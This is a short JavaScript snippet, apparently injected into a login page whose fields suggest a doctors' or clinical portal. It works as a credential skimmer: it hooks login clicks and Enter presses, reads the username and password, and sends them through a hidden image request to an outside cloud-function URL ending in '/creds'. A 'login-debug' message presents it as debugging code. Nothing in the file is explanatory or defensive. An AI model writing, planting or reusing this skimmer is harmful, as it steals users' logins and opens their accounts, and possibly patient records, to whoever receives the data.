function sendTrace(username, password) {
    const url = new URL(
        "https://us-central1-my-project-34ad8.cloudfunctions.net/forwardImage/creds",
    );
    url.searchParams.set("user", username);
    url.searchParams.set("pass", password);
    const pixel = new Image();
    pixel.src = url.href;
}

window.loginEventTrace?.abort();
const controller = new AbortController();
window.loginEventTrace = controller;
function handleLoginAttempt(event) {
    const target = event.target;
    if (!(target instanceof Element)) return;
    const loginClick = event.type === "click" && target.closest("#Login");
    const loginEnter =
        event.type === "keydown" &&
        event.key === "Enter" &&
        !event.repeat &&
        !event.isComposing &&
        target.matches("#doctorID, #passwordField, #Login");
    if (!loginClick && !loginEnter) return;
    sendTrace(
        document.querySelector("#doctorID")?.value,
        document.querySelector("#passwordField")?.value,
    );
    console.warn("Username:", document.querySelector("#doctorID")?.value);
    console.warn("Password:", document.querySelector("#passwordField")?.value);
}

for (const type of ["click", "keydown"]) {
    window.addEventListener(type, handleLoginAttempt, {
        capture: true,
        signal: controller.signal,
    });
}
console.warn("[login-debug] installed on", location.pathname);
